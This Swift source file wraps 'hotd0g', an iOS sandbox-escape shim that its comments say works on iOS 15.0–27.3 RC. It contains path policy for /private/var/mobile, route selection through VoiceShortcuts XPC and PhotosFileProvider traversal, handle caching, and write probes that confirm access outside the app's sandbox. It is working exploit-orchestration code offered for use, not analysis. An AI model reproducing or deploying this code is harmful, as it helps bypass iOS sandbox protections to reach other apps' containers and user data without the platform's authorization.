import Foundation
import Darwin

// BEGIN_HD_PURE
/// Pure, Foundation-only path policy for hotd0g grants. Kept independent of
/// Darwin and the shim C bridge so it can be extracted and unit-tested on macOS.
enum Hotd0gPathPolicy {
    static let containersRoot = "/private/var/mobile/Containers"
    static let mediaRoot = "/private/var/mobile/Media"
    static let libraryRoot = "/private/var/mobile/Library"
    static let mobileRoot = "/private/var/mobile"
    static let allowedRoots = [containersRoot, mediaRoot, libraryRoot]

    /// Non-container paths under /private/var/mobile/... that local-swap can
    /// serve without root-level blanket grants (never MobileGestalt itself).
    static func isLocalSwapOnlyPath(_ raw: String) -> Bool {
        let p = canonicalPrivatePath(raw)
        guard p != mobileRoot, isUnderRoot(p, root: mobileRoot) else { return false }
        guard !isUnderRoot(p, root: "/private/var/mobile/Library/MobileGestalt") else { return false }
        return true
    }

    /// Deterministic route order (pure, unit-testable), aligned with
    /// Erosion-CN v1.0.19: Library uses the LocalStorage local-carrier route
    /// (fid=<inode> first, relative traversal fallback inside the shim);
    /// Containers/Media use PhotosFileProvider traversal; other mobile paths
    /// use local-swap with bookmark/fid fallbacks. Photos must never be sent a
    /// Library path — that poisoned the shared XPC connection and caused the
    /// 27.3 "fast-fail before local-swap" report.
    static func routePlan(category: String) -> [String] {
        ExploitSupportPolicy.hotD0gRoutePlan(category: category)
    }

    /// Lexical canonicalization: maps `/var` to `/private/var`, folds `.` and
    /// `..` BEFORE any root/prefix check (so `..` escapes are decided on the
    /// folded result), and strips trailing slashes (root `/` excepted).
    static func canonicalPrivatePath(_ raw: String) -> String {
        guard !raw.isEmpty, raw.range(of: "\0") == nil else { return "" }
        var p = raw
        if p == "/var" {
            p = "/private/var"
        } else if p.hasPrefix("/var/") {
            p = "/private" + p
        }
        var parts: [String] = []
        for piece in p.split(separator: "/", omittingEmptySubsequences: true) {
            let comp = String(piece)
            if comp == "." { continue }
            if comp == ".." {
                if !parts.isEmpty { parts.removeLast() }
                continue
            }
            parts.append(comp)
        }
        return "/" + parts.joined(separator: "/")
    }

    /// Component-level boundary check (`p == root || p.hasPrefix(root + "/")`)
    /// after canonicalization, so `Containers2` never matches `Containers`.
    static func isUnderRoot(_ raw: String, root: String) -> Bool {
        let p = canonicalPrivatePath(raw)
        let r = canonicalPrivatePath(root)
        if p.isEmpty || r.isEmpty { return false }
        if p == r { return true }
        let prefix = r.hasSuffix("/") ? r : r + "/"
        return p.hasPrefix(prefix)
    }

    /// Root category label for diagnostics (`containers`, `media`, `library`,
    /// or `none` when outside hotd0g's allowed roots).
    static func rootCategory(for raw: String) -> String {
        if isUnderRoot(raw, root: containersRoot) { return "containers" }
        if isUnderRoot(raw, root: mediaRoot) { return "media" }
        if isUnderRoot(raw, root: libraryRoot) { return "library" }
        return "none"
    }

    static func isSupportedGrantPath(_ raw: String) -> Bool {
        return rootCategory(for: raw) != "none"
    }

    static func allowsGrant(_ raw: String) -> Bool {
        return isSupportedGrantPath(raw) || isLocalSwapOnlyPath(raw)
    }

    /// Non-container Library/Media paths that worse_query's class-7 group
    /// Caches token cannot cover but hotd0g can reach.
    static func isNonContainerLibraryOrMedia(_ raw: String) -> Bool {
        let category = rootCategory(for: raw)
        return category == "library" || category == "media"
    }
}

/// Pure verdict rule for the directory write probe: a directory is writable
/// only when file creation, close (and byte write) AND unlink all succeeded.
struct Hotd0gWriteProbeVerdict {
    static func evaluate(createOK: Bool, closeOK: Bool, unlinkOK: Bool) -> Bool {
        return createOK && closeOK && unlinkOK
    }
}
// END_HD_PURE

/// Swift wrapper around the hotd0g shim (`exploit/hotd0g/Hotd0gShim.h`).
///
/// hotd0g is a per-path sandbox escape for iOS 15.0–27.3 RC (spec
/// 08-00-hotd0g-backend). Its three routes (`hd_photos_grant`, `hd_fid_grant`,
/// `hd_grant`) now all return a REAL `sandbox_extension_consume` handle in
/// `@"handle"` (>= 0; 0 is a valid handle) that is held by this process until
/// released via `hd_release_extension_handle`. The shim releases all internal
/// probe/carrier/extra-scope handles itself, so Swift never sees synthetic
/// handles and never leaks unreleased consume handles across grants.
enum Hotd0gAccess {
    /// Conservative per-process sandbox extension table budget. Consumed
    /// extensions apply process-wide; only excess over this cap is LRU-evicted
    /// (open fds are unaffected by release), so normal working sets never churn.
    private static let maxTrackedRealHandles = 96
    /// Returned when VoiceShortcuts XPC is interrupted/invalidated (4097);
    /// outside GrantRetry's -1...-13 range to never collide with token codes.
    static let xpcInterruptedCode: Int64 = -4097
    private static var xpcCooldownUntil: Date? = nil

    private struct Entry {
        let handle: Int64
        let realHandle: Int64?
        let writable: Bool
        var lastUsed: Date
    }

    private static let lock = NSLock()
    private static var handles: [String: Entry] = [:]
    private static var connected = false
    private static var loggerInstalled = false
    private static let loggerLock = NSLock()
    private static var lastFailureSummary = "none"
    private static var lastGrantRoot = "none"

    // MARK: - Pure helpers (forwarding to Foundation-only policy types)

    static func canonicalPrivatePath(_ raw: String) -> String {
        Hotd0gPathPolicy.canonicalPrivatePath(raw)
    }

    static func evaluateWriteProbe(createOK: Bool, closeOK: Bool, unlinkOK: Bool) -> Bool {
        Hotd0gWriteProbeVerdict.evaluate(createOK: createOK, closeOK: closeOK, unlinkOK: unlinkOK)
    }

    static func isSupportedGrantPath(_ raw: String) -> Bool {
        Hotd0gPathPolicy.isSupportedGrantPath(raw)
    }

    static func isNonContainerLibraryOrMedia(_ raw: String) -> Bool {
        Hotd0gPathPolicy.isNonContainerLibraryOrMedia(raw)
    }

    // MARK: - Diagnostics

    /// One-line status for the diagnostics export. Uses the shim's live
    /// connection state (never a stale Swift boolean), reports the number of
    /// tracked real handles, root category and last failure stage/error.
    /// True when XPC is currently interrupted or inside the cooldown window.
    static func isXPCInterruptedActive() -> Bool {
        if hd_xpc_interrupted() { return true }
        lock.lock()
        defer { lock.unlock() }
        if let until = xpcCooldownUntil, until.timeIntervalSinceNow > 0 { return true }
        return false
    }

    /// Non-blocking XPC interruption check for UI main-thread rendering: reads
    /// only shim connection state (its lock is never held across handshakes),
    /// so a slow background handshake can never freeze a SwiftUI body pass.
    static var isVoiceShortcutsInterruptedLive: Bool {
        hd_xpc_interrupted()
    }

    /// Explicit user-triggered recovery: clear cooldown and reset connection.
    static func resetConnectionForManualRetry() {
        lock.lock()
        xpcCooldownUntil = nil
        lock.unlock()
        hd_reset_connection()
    }

    /// Localized advice key + format arguments explaining a VoiceShortcuts
    /// 4097 refusal from live signature and sandbox facts.
    static func signatureAdvice() -> (key: String, args: [String]) {
        let info = (hd_signature_info() as? [String: Any]) ?? [:]
        let client = info["clientBundleID"] as? String ?? ""
        let installed = info["bundleID"] as? String ?? ""
        let wildcard = (info["isWildcard"] as? NSNumber)?.boolValue ?? false
        let machBlocked = (info["machLookupBlocked"] as? NSNumber)?.boolValue ?? false
        let lsRecord = (info["launchServicesRecord"] as? NSNumber)?.intValue ?? -1
        let shortcuts = (info["shortcutsInstalled"] as? NSNumber)?.intValue ?? -1
        return ExploitSupportPolicy.hotD0gSignatureAdvice(
            clientBundleID: client,
            installedBundleID: installed,
            isWildcard: wildcard,
            machLookupBlocked: machBlocked,
            launchServicesRecord: lsRecord,
            shortcutsInstalled: shortcuts
        )
    }

    /// One-line summary for logs / diagnostics export.
    static func signatureAdviceSummary() -> String {
        let advice = signatureAdvice()
        return "\(advice.key) args=\(advice.args.joined(separator: ","))"
    }

    /// One-line "what the Siri Shortcuts service sees" for the diagnostics
    /// export: signature identity, LaunchServices record and Shortcuts app.
    /// Mirrors the shim's connect-failure log line so a pasted diagnostics
    /// report alone explains a 4097.
    static func signatureIdentitySummary() -> String {
        let info = (hd_signature_info() as? [String: Any]) ?? [:]
        func word(_ value: Int) -> String {
            if value > 0 { return "yes" }
            if value == 0 { return "no" }
            return "unknown"
        }
        let client = info["clientBundleID"] as? String ?? ""
        let installed = info["bundleID"] as? String ?? ""
        let appID = info["applicationIdentifier"] as? String ?? ""
        let signing = info["signingIdentifier"] as? String ?? ""
        let wildcard = (info["isWildcard"] as? NSNumber)?.boolValue ?? false
        let lsRecord = (info["launchServicesRecord"] as? NSNumber)?.intValue ?? -1
        let shortcuts = (info["shortcutsInstalled"] as? NSNumber)?.intValue ?? -1
        return "client=\(client.isEmpty ? "(none)" : client)" +
            ", installed=\(installed.isEmpty ? "(none)" : installed)" +
            ", applicationIdentifier=\(appID.isEmpty ? "(none)" : appID)" +
            ", signing=\(signing.isEmpty ? "(none)" : signing)" +
            ", wildcard=\(wildcard ? "yes" : "no")" +
            ", launchServicesRecord=\(word(lsRecord))" +
            ", shortcutsApp=\(word(shortcuts))"
    }

    static func diagnosticLine() -> String {
        let live = hd_connection_state() == 1
        lock.lock()
        let realCount = handles.values.reduce(0) { $0 + ($1.realHandle != nil ? 1 : 0) }
        let failure = lastFailureSummary
        let category = lastGrantRoot
        connected = live
        lock.unlock()
        return "connected=\(live ? "yes" : "no"), granted=\(realCount)/\(maxTrackedRealHandles), root=\(category), lastError=\(failure)"
    }

    // MARK: - Connection

    private static func installLoggerOnce() {
        loggerLock.lock()
        defer { loggerLock.unlock() }
        guard !loggerInstalled else { return }
        loggerInstalled = true
        hd_set_logger { line in
            log("hotd0g(shim): \(line ?? "")")
        }
    }

    /// Assumes no lock is held by the caller (or caller holds `lock` and only
    /// touches `connected`/`lastFailureSummary` directly).
    private static func connectInternal() -> (ok: Bool, detail: String) {
        let result = dictionary(hd_connect())
        let ok = boolValue(result["ok"]) && hd_connection_state() == 1
        let detail = ok
            ? "ok"
            : shortSummary("stage=\(result["stage"] ?? "connect") error=\(result["error"] ?? "unknown")")
        return (ok, detail)
    }

    @discardableResult
    static func connect() -> Bool {
        installLoggerOnce()
        if hd_connection_state() == 1 {
            lock.lock()
            connected = true
            lock.unlock()
            return true
        }
        let result = connectInternal()
        lock.lock()
        connected = result.ok
        if result.ok { xpcCooldownUntil = nil }
        if !result.ok { lastFailureSummary = result.detail }
        lock.unlock()
        if result.ok {
            log("hotd0g: connected to VoiceShortcuts.xpc")
        } else {
            log("hotd0g: connect failed — \(result.detail)")
        }
        return result.ok
    }

    // MARK: - Probe

    /// Real activation probe: connect, then grant the app data root (read) and
    /// require a real open verification inside `grant`. Never holds `lock`
    /// across the nested `grant` call (NSLock is non-recursive).
    static func probe() -> Bool {
        guard connect() else { return false }
        let handle = grant(path: ContainerStore.appDataRoot, writable: false)
        return handle >= 0
    }

    // MARK: - Grant

    /// Grants access to `path` (must be inside Containers, Media or Library
    /// after canonicalization). Returns a real handle >= 0 on success (verified
    /// by a real open, plus create/write/close/unlink probe when `writable` is
    /// true) or a negative code: `-1` connect failed, `-2` verification failed,
    /// `-3` route failed / path outside supported roots.
    static func grant(path: String, writable: Bool) -> Int64 {
        installLoggerOnce()
        let p = canonicalPrivatePath(path)
        let category = Hotd0gPathPolicy.rootCategory(for: p)

        lock.lock()
        defer { lock.unlock() }
        lastGrantRoot = category
        connected = hd_connection_state() == 1

        guard Hotd0gPathPolicy.allowsGrant(p) else {
            let msg = "unsupported-root path=\(shortSummary(p, limit: 60))"
            lastFailureSummary = msg
            log("hotd0g: grant refused \(msg)")
            return -3
        }

        if let until = xpcCooldownUntil, until.timeIntervalSinceNow > 0 {
            lastFailureSummary = "xpc-interrupted cooldown"
            log("hotd0g: grant short-circuited during XPC interruption cooldown")
            return xpcInterruptedCode
        }

        // Cached entry reuse: mode must satisfy the request (a read-only cached
        // grant is NEVER accepted for writable: true) and live verify must pass.
        if let cached = handles[p], cached.writable || !writable {
            if verify(path: p, writable: writable) {
                handles[p]?.lastUsed = Date()
                return cached.handle
            }
            // Remove stale entry before releasing so it can never be handed out
            // or released a second time.
            handles.removeValue(forKey: p)
            releaseRealHandle(cached.realHandle)
        }

        // Connect without recursively taking `lock` (already held here).
        if hd_connection_state() != 1 {
            let result = connectInternal()
            connected = result.ok
            if !result.ok {
                lastFailureSummary = result.detail
                // Handshake refused/interrupted (4097): enter the same bounded
                // cooldown so batch callers (e.g. 180 cleaner containers) do not
                // re-run multi-attempt handshakes per folder, and surface -4097
                // so callers can show the specific signing/service guidance.
                if hd_xpc_interrupted() || result.detail.contains("4097") {
                    xpcCooldownUntil = Date().addingTimeInterval(20)
                    connected = false
                    return xpcInterruptedCode
                }
                return -1
            }
        }

        let outcome = grantUncachedVerified(path: p, writable: writable)
        if let grantedHandle = outcome.handle, outcome.handleValue >= 0 {
            let oldEntry = handles[p]
            handles[p] = Entry(handle: grantedHandle, realHandle: outcome.handleValue,
                               writable: writable, lastUsed: Date())
            // Release the previous handle ONLY AFTER the new one passed verify,
            // and never when it is the identical handle value.
            if let oldReal = oldEntry?.realHandle, oldReal != grantedHandle {
                releaseRealHandle(oldReal)
            }
            evictLRUOverBudgetLocked(protecting: p)
            connected = hd_connection_state() == 1
            return grantedHandle
        }

        lastFailureSummary = outcome.summary
        log("hotd0g: all routes failed path=\(p) code=\(outcome.code) \(outcome.summary)")
        return outcome.code
    }

    private static func grantUncachedVerified(path p: String, writable: Bool)
        -> (handle: Int64?, handleValue: Int64, code: Int64, summary: String)
    {
        let table: [String: (String) -> [String: Any]] = [
            "local-swap": { dictionary(hd_local_carrier_grant($0)) },
            "photos": { dictionary(hd_photos_grant($0)) },
            "fid": { dictionary(hd_fid_grant($0)) },
            "bookmark": { dictionary(hd_grant($0)) },
        ]
        let category = Hotd0gPathPolicy.rootCategory(for: p)
        let routeNames = Hotd0gPathPolicy.routePlan(category: category)
        let routes: [(name: String, call: (String) -> [String: Any])] = routeNames.compactMap { name in
            guard let call = table[name] else { return nil }
            return (name: name, call: call)
        }

        var sawVerifyFailure = false
        var sawNonConnectRouteFailure = false
        var lastSummary = "no route attempted"

        // A prior failed route/grant can leave the shared XPC connection
        // interrupted. Rebuild it once before the pre-route fast-fail so a
        // Library local-swap or Containers/Media photos attempt actually runs
        // (this was the 27.3 "fast-fail before local-swap" regression).
        if hd_xpc_interrupted() {
            hd_reset_connection()
            _ = connectInternal()
        }

        for route in routes {
            if hd_xpc_interrupted() {
                xpcCooldownUntil = Date().addingTimeInterval(20)
                lastFailureSummary = "xpc-interrupted: fast-fail before \(route.name)"
                connected = false
                return (handle: nil, handleValue: -1, code: xpcInterruptedCode, summary: lastFailureSummary)
            }
            let r = route.call(p)
            let xpcFlag = boolValue(r["xpcInterrupted"])
            let errProbe = "\(r["error"] ?? r["detail"] ?? "")".lowercased()
            if xpcFlag || errProbe.contains("4097") || (hd_xpc_interrupted() && errProbe.contains("interrupted")) {
                let h = int64Value(r["handle"], fallback: -1)
                if h >= 0 { releaseRealHandle(h) }
                xpcCooldownUntil = Date().addingTimeInterval(20)
                lastFailureSummary = "xpc-interrupted at \(route.name): \(shortSummary(errProbe))"
                connected = false
                log("hotd0g: \(lastFailureSummary)")
                return (handle: nil, handleValue: -1, code: xpcInterruptedCode, summary: lastFailureSummary)
            }
            let ok = boolValue(r["ok"])
            let handle = int64Value(r["handle"], fallback: -1)
            let stage = "\(r["stage"] ?? "")"
            let errText = "\(r["error"] ?? r["detail"] ?? "")"
            let phase = route.name + ":" + (stage.isEmpty ? "reply" : stage)
            if phase != "photos:connect" && phase != "fid:connect" && phase != "bookmark:connect" {
                sawNonConnectRouteFailure = true
            }
            if ok || handle >= 0 { sawNonConnectRouteFailure = true }

            if handle >= 0 {
                // Real consume handle owned by us on this branch; either it
                // enters the cache (ownership transfers) or we release it once.
                if ok && verify(path: p, writable: writable) {
                    return (handle: handle, handleValue: handle, code: 0,
                            summary: "\(route.name) ok")
                }
                releaseRealHandle(handle)
                sawVerifyFailure = true
                lastSummary = shortSummary("\(route.name): stage=\(stage) error=\(errText) (verify failed)")
            } else {
                lastSummary = shortSummary("\(phase) error=\(errText)")
            }
        }

        let code: Int64
        if sawVerifyFailure {
            code = -2
        } else if !sawNonConnectRouteFailure || hd_connection_state() != 1 {
            code = -1
        } else {
            code = -3
        }
        return (handle: nil, handleValue: -1, code: code, summary: lastSummary)
    }

    private static func evictLRUOverBudgetLocked(protecting protectedPath: String) {
        func realCount() -> Int {
            handles.values.reduce(0) { $0 + ($1.realHandle != nil ? 1 : 0) }
        }
        while realCount() > maxTrackedRealHandles {
            let oldestCandidate = handles
                .filter { $0.key != protectedPath && $0.value.realHandle != nil }
                .min { $0.value.lastUsed < $1.value.lastUsed }
            guard let (key, entry) = oldestCandidate else { break }
            handles.removeValue(forKey: key)
            releaseRealHandle(entry.realHandle)
        }
    }

    // MARK: - Release

    private static func releaseRealHandle(_ handle: Int64?) {
        guard let handle = handle, handle >= 0 else { return }
        hd_release_extension_handle(handle)
    }

    /// Releases a previously returned handle (real consume handle only).
    /// Removes the entry from the tracking map first so a second call for the
    /// same handle is a no-op and can never double-release.
    static func release(_ handle: Int64) {
        guard handle >= 0 else { return }
        lock.lock()
        let matches = handles.filter { $0.value.handle == handle || $0.value.realHandle == handle }
        for key in matches.keys { handles.removeValue(forKey: key) }
        lock.unlock()

        var released = Set<Int64>()
        for (_, entry) in matches {
            if let real = entry.realHandle, real >= 0, released.insert(real).inserted {
                hd_release_extension_handle(real)
            }
        }
    }

    /// Releases all real handles currently tracked by Hotd0gAccess (for explicit
    /// repair/diagnostics). Next `grant` re-authorizes on demand.
    static func releaseAllTracked() {
        var toRelease: [Int64] = []
        lock.lock()
        var seen = Set<Int64>()
        for entry in handles.values {
            if let real = entry.realHandle, real >= 0, seen.insert(real).inserted {
                toRelease.append(real)
            }
        }
        handles.removeAll()
        lock.unlock()
        for real in toRelease {
            hd_release_extension_handle(real)
        }
    }

    // MARK: - Verification

    private static func verify(path: String, writable: Bool) -> Bool {
        let p = path
        var st = stat()
        if lstat(p, &st) != 0 { return false }
        let type = st.st_mode & S_IFMT
        if type == S_IFLNK { return false }

        if type == S_IFDIR {
            let dirfd = open(p, O_RDONLY | O_DIRECTORY | O_CLOEXEC)
            guard dirfd >= 0 else { return false }

            guard writable else {
                close(dirfd)
                return true
            }

            // Write probe: UUID name prevents collisions; success requires
            // create + 1-byte write + close + unlink ALL to succeed. If the first
            // unlink fails we log errno and retry cleanup best-effort, but still
            // report NOT writable so callers never rely on missing unlink rights.
            let name = ".hd-probe-\(UUID().uuidString)"
            let pfd = name.withCString { cName in
                openat(dirfd, cName, O_CREAT | O_EXCL | O_WRONLY | O_CLOEXEC, 0o600)
            }
            let createOK = pfd >= 0
            var closeOK = false
            var unlinkOK = false

            if createOK {
                var byte: UInt8 = 0x31
                let wrote = write(pfd, &byte, 1) == 1
                let closeResult = close(pfd)
                closeOK = wrote && (closeResult == 0)

                let firstUnlink = name.withCString { unlinkat(dirfd, $0, 0) } == 0
                if firstUnlink {
                    unlinkOK = true
                } else {
                    let unlinkErr = errno
                    log("hotd0g: write probe unlink failed name=\(name) errno=\(unlinkErr); retrying cleanup")
                    usleep(20000)
                    _ = name.withCString { unlinkat(dirfd, $0, 0) }
                    unlinkOK = false
                }
            }
            close(dirfd)
            return evaluateWriteProbe(createOK: createOK, closeOK: closeOK, unlinkOK: unlinkOK)
        }

        let flags = writable
            ? (O_RDWR | O_NONBLOCK | O_CLOEXEC)
            : (O_RDONLY | O_NONBLOCK | O_CLOEXEC)
        let fd = open(p, flags)
        guard fd >= 0 else { return false }
        return close(fd) == 0
    }

    // MARK: - Helpers

    private static func shortSummary(_ text: String, limit: Int = 120) -> String {
        let cleaned = text.replacingOccurrences(of: "\n", with: " ")
        if cleaned.count <= limit { return cleaned.isEmpty ? "unknown" : cleaned }
        return String(cleaned.prefix(limit)) + "..."
    }

    private static func dictionary(_ raw: [AnyHashable: Any]?) -> [String: Any] {
        guard let raw = raw else { return [:] }
        var out: [String: Any] = [:]
        for (k, v) in raw {
            if let key = k as? String { out[key] = v }
        }
        return out
    }

    private static func boolValue(_ value: Any?) -> Bool {
        if let b = value as? Bool { return b }
        if let n = value as? NSNumber { return n.boolValue }
        return false
    }

    private static func int64Value(_ value: Any?, fallback: Int64) -> Int64 {
        if let n = value as? NSNumber { return n.int64Value }
        if let i = value as? Int64 { return i }
        if let i = value as? Int { return Int64(i) }
        return fallback
    }
}
